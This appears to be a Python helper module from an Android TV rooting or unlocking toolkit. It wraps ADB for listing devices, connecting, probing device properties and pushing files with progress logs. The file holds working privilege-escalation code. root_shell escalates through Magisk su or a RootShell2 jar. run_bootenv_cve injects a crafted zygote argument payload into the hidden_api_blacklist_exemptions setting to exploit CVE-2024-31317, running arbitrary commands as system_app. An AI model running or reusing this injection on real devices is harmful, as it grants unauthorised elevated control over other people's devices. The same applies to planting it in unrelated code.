import base64
import json
import pathlib
import subprocess
import time
from typing import Dict, List, Optional, Tuple


_ASSETS_BIN = pathlib.Path(__file__).resolve().parent.parent / "assets" / "bin"


def _resolve_cmd(cmd: List[str]) -> List[str]:
    if not cmd:
        return cmd
    exe = cmd[0]
    if exe in ("adb", "fastboot"):
        cand = _ASSETS_BIN / f"{exe}.exe"
        if cand.is_file():
            return [str(cand), *cmd[1:]]
        cand_unix = _ASSETS_BIN / exe
        if cand_unix.is_file():
            return [str(cand_unix), *cmd[1:]]
    return cmd


def run(cmd: List[str], timeout: int = 30) -> Tuple[int, str, str]:
    try:
        p = subprocess.run(_resolve_cmd(cmd), capture_output=True, text=True, timeout=timeout)
        return p.returncode, p.stdout.strip(), p.stderr.strip()
    except Exception as e:
        return -1, "", str(e)


def adb_devices() -> List[Dict[str, str]]:
    rc, out, _ = run(["adb", "devices", "-l"], timeout=10)
    if rc != 0:
        return []
    devs = []
    for line in out.splitlines()[1:]:
        line = line.strip()
        if not line:
            continue
        parts = line.split()
        if len(parts) < 2:
            continue
        serial, state = parts[0], parts[1]
        meta = {}
        for tok in parts[2:]:
            if ":" in tok:
                k, v = tok.split(":", 1)
                meta[k] = v
        devs.append({"serial": serial, "state": state, "meta": meta})
    return devs


def adb_connect(ip: str, port: int = 5555) -> Tuple[bool, str]:
    target = f"{ip}:{port}" if ":" not in ip else ip
    rc, out, err = run(["adb", "connect", target], timeout=15)
    msg = out or err
    if rc == 0 and "already connected" in msg.lower():
        st_rc, st_out, st_err = run(["adb", "-s", target, "get-state"], timeout=5)
        if st_rc != 0 and "unauthorized" in f"{st_out} {st_err}".lower():
            run(["adb", "disconnect", target], timeout=5)
            rc, out, err = run(["adb", "connect", target], timeout=15)
            msg = out or err
    ok = rc == 0 and ("connected" in msg.lower() or "already connected" in msg.lower())
    return ok, msg


def adb_shell(serial: str, script: str, timeout: int = 30) -> Tuple[int, str, str]:
    p = subprocess.run(
        _resolve_cmd(["adb", "-s", serial, "shell", "sh"]),
        input=script,
        capture_output=True,
        text=True,
        timeout=timeout,
    )
    return p.returncode, p.stdout.strip(), p.stderr.strip()


def root_shell(
    serial: str,
    script: str,
    rootshell_jar: str = "/data/local/tmp/rootshell2.jar",
    timeout: int = 60,
) -> Tuple[int, str, str]:
    """Execute script as uid=0 via adbd root, Magisk su, or RootShell2."""
    rc, out, _ = adb_shell(serial, "id -u", timeout=10)
    if rc == 0 and out.strip() == "0":
        return adb_shell(serial, script, timeout=timeout)

    rc_su, out_su, _ = adb_shell(serial, "PATH=/debug_ramdisk:/sbin:$PATH; command -v su >/dev/null 2>&1 && su -c 'id -u'", timeout=10)
    if rc_su == 0 and out_su.strip() == "0":
        b64 = base64.b64encode(script.encode("utf-8")).decode("ascii")
        tmp_sh = "/data/local/tmp/_ojtk_su.sh"
        cmd = (
            f"echo {b64} | base64 -d > {tmp_sh} && chmod 755 {tmp_sh} && "
            f"PATH=/debug_ramdisk:/sbin:$PATH su -c 'sh {tmp_sh}'; _r=$?; rm -f {tmp_sh}; exit $_r"
        )
        return adb_shell(serial, cmd, timeout=timeout)

    tmp_sh = "/data/local/tmp/_ojtk_rs.sh"
    b64 = base64.b64encode(script.encode("utf-8")).decode("ascii")
    wrapper = (
        f"echo {b64} | base64 -d > {tmp_sh} && chmod 755 {tmp_sh} && "
        f"CLASSPATH={rootshell_jar} /system/bin/app_process / RootShell2 -c 'sh {tmp_sh}'; "
        f"_r=$?; rm -f {tmp_sh}; exit $_r"
    )
    return adb_shell(serial, wrapper, timeout=timeout)


def probe_device(serial: str) -> Dict[str, object]:
    for d in adb_devices():
        if d["serial"] == serial and d["state"] == "unauthorized":
            return {
                "serial": serial,
                "ok": False,
                "unauthorized": True,
                "error": "ADB unauthorized: click 'Allow USB debugging' on TV screen.",
            }
    script = """
echo "MODEL=$(getprop ro.product.model)"
echo "DEVICE=$(getprop ro.product.device)"
echo "ABI=$(getprop ro.product.cpu.abi)"
echo "BOARD=$(getprop ro.product.board)"
echo "PLATFORM=$(getprop ro.board.platform)"
echo "FP=$(getprop ro.build.fingerprint)"
echo "DISPLAY_ID=$(getprop ro.build.display.id)"
echo "SDK=$(getprop ro.build.version.sdk)"
echo "REL=$(getprop ro.build.version.release)"
echo "ASB=$(getprop ro.build.version.security_patch)"
echo "SLOT=$(getprop ro.boot.slot_suffix)"
echo "VBOOT=$(getprop ro.boot.verifiedbootstate)"
echo "SERIAL=$(getprop ro.boot.serialno)"
echo "SELINUX=$(getenforce)"
echo "UID=$(id -u)"
echo "VERITY=$(ls /dev/block/mapper/*-verity 2>/dev/null | wc -l)"
echo "UDC=$(ls /sys/class/udc/ 2>/dev/null | tr '\\n' ' ')"
echo "ROOTSHELL=$([ -f /data/local/tmp/rootshell2.jar ] && echo 1 || echo 0)"
MAGISK_BIN=$(PATH=/debug_ramdisk:/sbin:$PATH command -v magisk 2>/dev/null || { [ -x /debug_ramdisk/magisk ] && echo /debug_ramdisk/magisk; } || { [ -x /sbin/magisk ] && echo /sbin/magisk; } || echo "")
echo "MAGISK_VER=$( ([ -n "$MAGISK_BIN" ] && $MAGISK_BIN -v 2>/dev/null) || (pgrep -x magiskd >/dev/null 2>&1 && echo installed) || echo none)"
echo "SU_OK=$( (PATH=/debug_ramdisk:/sbin:$PATH command -v su >/dev/null 2>&1 && PATH=/debug_ramdisk:/sbin:$PATH su -c 'id -u' 2>/dev/null) || echo no)"
echo "HOME_ACT=$(cmd package resolve-activity --brief -a android.intent.action.MAIN -c android.intent.category.HOME 2>/dev/null | tail -n 1)"
echo "ADB_SECURE=$(getprop ro.adb.secure)"
echo "DATA_DF=$(df -h /data 2>/dev/null | tail -n 1)"
"""
    rc, out, err = adb_shell(serial, script, timeout=20)
    info: Dict[str, object] = {"serial": serial, "ok": rc == 0, "error": err}
    for line in out.splitlines():
        if "=" in line:
            k, v = line.split("=", 1)
            info[k.strip()] = v.strip()
    info["verity_active"] = int(info.get("VERITY", "0") or 0) > 0
    info["unlocked"] = info.get("VBOOT") == "orange"
    info["permissive"] = info.get("SELINUX") == "Permissive"
    info["is_root_adb"] = info.get("UID") == "0"
    info["has_magisk"] = (info.get("MAGISK_VER", "none") not in ("", "none")) or (info.get("SU_OK") == "0")
    info["adb_rsa_auth"] = info.get("ADB_SECURE") == "1"
    return info


def run_bootenv_cve(serial: str, bootenv_jar: pathlib.Path, args_list: List[str], log_fn=print) -> Tuple[bool, str]:
    """Execute BootEnv commands independently (non-&&-brittle) as system_app (uid 1000) via CVE-2024-31317."""
    rc, cur, _ = adb_shell(serial, "settings get global hidden_api_blacklist_exemptions", timeout=10)
    if cur != "null":
        return False, f"Aborting: hidden_api_blacklist_exemptions is not null ({cur!r}). Clear it first."

    jar_b64 = base64.b64encode(bootenv_jar.read_bytes()).decode("ascii")
    boot_cmds = [f"CLASSPATH=/cache/be.jar:/vendor/framework/droidlogic.jar /system/bin/app_process / BootEnv {a}" for a in args_list]
    full_cmd = f"echo {jar_b64} | base64 -d > /cache/be.jar && {{ " + "; ".join(boot_cmds) + "; }"

    payload = (
        "LClass1;->method1(\n14\n--runtime-args\n--setuid=1000\n--setgid=1000\n--setgroups=1000\n"
        "--runtime-flags=43267\n--target-sdk-version=29\n--nice-name=bootenv31317\n--invoke-with\n"
        f"{full_cmd} ;\n--app-data-dir=/data/user/0/com.android.tv.settings\n"
        "--seinfo=platform:system_app:targetSdkVersion=29:complete\n--package-name=com.android.tv.settings\n"
        "android.app.ActivityThread"
    )
    p_b64 = base64.b64encode(payload.encode("utf-8")).decode("ascii")
    inject_script = f"""
logcat -c
settings put global hidden_api_blacklist_exemptions "$(echo {p_b64} | base64 -d)"
am force-stop com.android.tv.settings
sleep 1
am start -n com.android.tv.settings/.MainSettings
sleep 2
settings delete global hidden_api_blacklist_exemptions
"""
    log_fn("Injecting CVE-2024-31317 BootEnv payload...")
    rc, out, err = adb_shell(serial, inject_script, timeout=25)
    _, rem, _ = adb_shell(serial, "settings get global hidden_api_blacklist_exemptions", timeout=10)
    if rem != "null":
        adb_shell(serial, "settings delete global hidden_api_blacklist_exemptions", timeout=10)
        _, rem2, _ = adb_shell(serial, "settings get global hidden_api_blacklist_exemptions", timeout=10)
        if rem2 != "null":
            return False, f"CRITICAL: failed to clear hidden_api_blacklist_exemptions ({rem2!r})"
    log_fn("hidden_api_blacklist_exemptions verified null. Waiting 10s for BootEnv...")
    time.sleep(10)
    _, logs, _ = adb_shell(serial, "logcat -d -s BootEnv:* SystemControl:* | tail -n 20", timeout=10)
    return rc == 0, logs or out or err


def _fmt_etr(seconds: int) -> str:
    if seconds <= 0:
        return "0s"
    m, s = divmod(seconds, 60)
    h, m = divmod(m, 60)
    if h:
        return f"{h}h {m:02d}m {s:02d}s"
    if m:
        return f"{m}m {s:02d}s"
    return f"{s}s"


def adb_push_with_progress(
    serial: str,
    src: pathlib.Path,
    dst: str,
    log_fn=print,
    poll_interval: float = 10.0,
    stall_timeout: float = 90.0,
) -> Tuple[int, str]:
    """Push file/directory via adb while logging progress every 10s and only aborting on stall."""
    if src.is_dir():
        total_bytes = sum(f.stat().st_size for f in src.rglob("*") if f.is_file())
        remote_dir = f"{dst.rstrip('/')}/{src.name}"
        probe_cmd = f"du -sk '{remote_dir}' 2>/dev/null || du -sk '{dst.rstrip('/')}' 2>/dev/null || echo 0"
    else:
        total_bytes = src.stat().st_size
        probe_cmd = f"stat -c %s '{dst}' 2>/dev/null || wc -c < '{dst}' 2>/dev/null || echo 0"

    p = subprocess.Popen(
        _resolve_cmd(["adb", "-s", serial, "push", str(src), dst]),
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT,
        text=True,
    )
    start_t = time.time()
    last_progress = start_t
    next_poll = start_t + poll_interval
    last_bytes = 0

    try:
        while p.poll() is None:
            now = time.time()
            if now >= next_poll:
                next_poll = now + poll_interval
                cur_bytes = last_bytes
                probe_ok = False
                try:
                    rc_q, out_q, _ = adb_shell(serial, probe_cmd, timeout=15)
                    if rc_q == 0 and out_q:
                        tok = out_q.strip().splitlines()[0].split()[0]
                        if tok.isdigit():
                            val = int(tok)
                            cur_bytes = val * 1024 if src.is_dir() else val
                            probe_ok = True
                except Exception:
                    probe_ok = False

                if cur_bytes > last_bytes:
                    last_bytes = cur_bytes
                    last_progress = now
                elif probe_ok and (now - last_progress >= stall_timeout):
                    raise RuntimeError(f"adb push {src.name} stalled (no data transferred for {int(stall_timeout)}s)")
                elif not probe_ok and (now - last_progress >= stall_timeout * 2):
                    raise RuntimeError(f"adb push {src.name} stalled (device unresponsive for {int(stall_timeout * 2)}s)")

                elapsed = max(now - start_t, 0.1)
                avg_bps = cur_bytes / elapsed
                speed_str = f"{avg_bps / (1024 * 1024):.2f} MB/s" if avg_bps >= 1024 * 1024 else f"{avg_bps / 1024:.0f} KB/s"
                cur_mb = cur_bytes / (1024 * 1024)
                tot_mb = max(total_bytes / (1024 * 1024), 0.01)
                pct = min(100.0, (cur_bytes / total_bytes) * 100.0) if total_bytes > 0 else 0.0
                etr_s = int((total_bytes - cur_bytes) / avg_bps) if avg_bps > 0 and total_bytes > cur_bytes else 0
                suffix = "" if probe_ok else " (probe busy)"
                log_fn(f"[push] {src.name}: {cur_mb:.1f} / {tot_mb:.1f} MB ({pct:.1f}%) | avg {speed_str} | ETR {_fmt_etr(etr_s)}{suffix}")
            time.sleep(0.5)
    finally:
        if p.poll() is None:
            p.kill()
            p.wait(timeout=5)

    out = (p.stdout.read() if p.stdout else "").strip()
    rc = p.returncode or 0
    if rc == 0 and total_bytes >= 1024 * 1024:
        elapsed = max(time.time() - start_t, 0.1)
        avg_bps = total_bytes / elapsed
        speed_str = f"{avg_bps / (1024 * 1024):.2f} MB/s" if avg_bps >= 1024 * 1024 else f"{avg_bps / 1024:.0f} KB/s"
        tot_mb = total_bytes / (1024 * 1024)
        log_fn(f"[push] {src.name}: {tot_mb:.1f} / {tot_mb:.1f} MB (100.0%) | avg {speed_str} | done in {_fmt_etr(int(elapsed))}")
    return rc, out
